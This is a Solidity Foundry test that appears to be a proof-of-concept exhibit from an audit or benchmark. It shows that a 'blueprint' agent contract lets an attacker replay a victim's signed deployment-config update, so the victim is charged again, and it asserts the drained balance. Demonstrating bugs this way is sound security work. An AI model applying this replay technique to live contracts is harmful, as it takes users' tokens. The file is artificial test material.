// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_391_L11_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant ATTACKER_PK = 0xA77AC;

    address private victim;
    address private attacker;
    bytes32 private projIssued;
    bytes32 private projPickup;
    bytes32 private reqIssued;
    bytes32 private reqPickup;

    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "server";
    string private constant UPDATED = "updatedConfig";
    string private constant SIGN_SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _adminConfig();
        _fundAndApprove();
        _createRequests();
        _checkIssuedReverts();
        _replayPickup();
    }

    function _adminConfig() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequests() private {
        projIssued = bytes32(uint256(0x1111));
        vm.prank(victim);
        reqIssued = blueprint.createAgentWithToken(
            projIssued, PROPOSAL, dummyAddress, SERVER, address(mockToken)
        );

        projPickup = bytes32(uint256(0x2222));
        vm.prank(victim);
        reqPickup = blueprint.createAgentWithToken(
            projPickup, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _checkIssuedReverts() private {
        bytes memory sig = _sign(projIssued, UPDATED);
        vm.prank(attacker);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projIssued, reqIssued, UPDATED, sig
        );
    }

    function _replayPickup() private {
        bytes memory sig = _sign(projPickup, UPDATED);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projPickup, reqPickup, UPDATED, sig
        );
        assertEq(mockToken.balanceOf(victim), 900e18, "first update cost");

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projPickup, reqPickup, UPDATED, sig
        );
        assertEq(mockToken.balanceOf(victim), 800e18, "replay did not drain");
    }

    function _sign(bytes32 project, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(project, config, SIGN_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
